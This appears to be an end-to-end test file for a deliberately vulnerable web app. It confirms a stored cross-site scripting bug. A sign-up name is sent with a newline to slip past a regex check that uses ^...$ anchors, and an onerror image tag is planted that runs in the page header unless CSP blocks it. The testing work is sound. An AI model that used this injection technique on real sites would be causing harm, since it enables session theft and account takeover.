import { test } from '@e2e-dev/web';
import { expect } from 'e2e';
import { randomBytes } from 'node:crypto';

// The hint's payload, with alert(1) swapped for a flag the test can read.
// Names are capped at 50 characters, so the flag name is short.
// ^...$ accepts the first line, so the second line reaches the header unescaped.
const tag = '<img src=x onerror=window.__rb=1>';

// The name field strips newlines, so the name is sent the way the hint says:
// from the page's console, with the form's own CSRF token. URLSearchParams keeps
// a bare \n; a multipart FormData body would turn it into \r\n, which ^...$ rejects.
async function signUp(port: number, app: { open(url: string): Promise<unknown> }, browser: any) {
  await browser.addInitScript(() => {
    (window as any).__cspViolations = 0;
    document.addEventListener('securitypolicyviolation', () => (window as any).__cspViolations++);
  });
  await app.open(`http://127.0.0.1:${port}/signup`);
  const id = randomBytes(3).toString('hex');
  const status = await browser.evaluate(async ({ name, email }: { name: string; email: string }) => {
    const data = new URLSearchParams(new FormData(document.querySelector('form')!) as any);
    data.set('user[name]', name);
    data.set('user[email]', email);
    data.set('user[password]', 'password123');
    data.set('user[password_confirmation]', 'password123');
    const res = await fetch('/signup', { method: 'POST', body: data, redirect: 'manual' });
    return res.type === 'opaqueredirect' ? 302 : res.status;
  }, { name: `e2e${id}\n${tag}`, email: `regex_${id}@example.com` });
  expect(status).toBe(302);
  await app.open(`http://127.0.0.1:${port}/tasks`);
}

const injected = (browser: any) =>
  browser.evaluate(() => !!document.querySelector('.nav-right img[onerror]'));

test('VULN: with CSP disabled, the tag in the name runs in the header', async ({ app, browser }) => {
  await signUp(3110, app, browser);
  await expect.poll(() => browser.evaluate('!!window.__rb')).toBe(true);
});

test('VULN: with CSP enabled, the tag in the name is in the header but blocked', async ({ app, browser }) => {
  await signUp(3109, app, browser);
  expect(await injected(browser)).toBe(true);
  await expect.poll(() => browser.evaluate('window.__cspViolations')).toBeGreaterThan(0);
  expect(await browser.evaluate('!!window.__rb')).toBe(false);
});
